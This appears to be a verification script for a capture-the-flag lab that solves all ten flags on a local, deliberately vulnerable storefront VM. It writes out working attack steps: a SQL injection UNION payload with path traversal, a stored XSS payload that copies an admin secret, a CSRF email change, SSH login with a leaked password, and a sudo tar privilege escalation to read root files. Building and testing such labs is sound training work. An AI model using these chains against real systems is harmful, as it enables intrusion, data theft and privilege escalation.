#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2211
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SVC_PASSWORD="Refresh2021!"
ADMIN_TOKEN="internal-review-admin-9f2c"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'palimpsest-intermediate-storefrontrefresh:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1: undocumented info-disclosure refresher =="
F1=$(SSH "curl -s http://localhost:5000/legacy/changelog_draft.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"

echo "== Flag 2: undocumented IDOR refresher (/api/profile/2) =="
F2=$(SSH "curl -s http://localhost:5000/api/profile/2" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"

echo "== Flag 3: SQLi UNION leak of a receipt path, then path traversal download =="
ENCODED_PAYLOAD=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"zzz' UNION SELECT 999, path, path FROM receipts WHERE id=501-- \"))")
LEAKED_PATH=$(SSH "curl -s 'http://localhost:5000/search-receipts?q=$ENCODED_PAYLOAD'" | grep -oE '#999 -- [^<]+' | sed 's/#999 -- //')
ENCODED_FILE=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$LEAKED_PATH")
F3=$(SSH "curl -s 'http://localhost:5000/download?file=$ENCODED_FILE'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 3 "$F3"

echo "== Flag 4: stored XSS, exfiltrated via the admin review bot (Node+jsdom) =="
SSH "curl -s -X POST http://localhost:5000/product/1/review --data-urlencode 'author=attacker' --data-urlencode 'body=<script>document.getElementById(\"exfil-slot\").textContent = document.getElementById(\"admin-secret\").textContent;</script>'" >/dev/null
SSH "curl -s -X POST http://localhost:5000/admin/run-review-bot --cookie 'admin_token=$ADMIN_TOKEN' --data 'product_id=1'" >/dev/null
sleep 2
F4=$(SSH "curl -s http://localhost:5000/admin/bot-result --cookie 'admin_token=$ADMIN_TOKEN'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"

echo "== Flag 5: CSRF via a plain state-changing GET =="
F5=$(SSH "curl -s 'http://localhost:5000/account/update-contact?email=attacker@evil.example'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 5 "$F5"

echo "== Flag 6: clickjacking (missing X-Frame-Options/CSP) =="
HEADERS=$(SSH "curl -sI http://localhost:5000/admin/approve-migration --cookie 'admin_token=$ADMIN_TOKEN'")
if echo "$HEADERS" | grep -qi 'x-frame-options\|content-security-policy'; then
    echo "Anti-framing header present -- box is not vulnerable as designed!" >&2
    exit 1
fi
F6=$(SSH "curl -s http://localhost:5000/admin/approve-migration --cookie 'admin_token=$ADMIN_TOKEN'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 6 "$F6"

echo "== Flag 7-8: SSH foothold with the leaked 'refresh_svc' credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null refresh_svc@localhost cat user.txt")
check 7 "$F7"
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null refresh_svc@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flag 9: root-only log, read via the 'tar' GTFOBins escape =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null refresh_svc@localhost 'sudo tar cf - /var/log/palimpsest_ops.log | tar xO'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 9 "$F9"

echo "== Flag 10: root.txt via the same escape =="
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null refresh_svc@localhost 'sudo tar cf - /root/root.txt | tar xO'")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
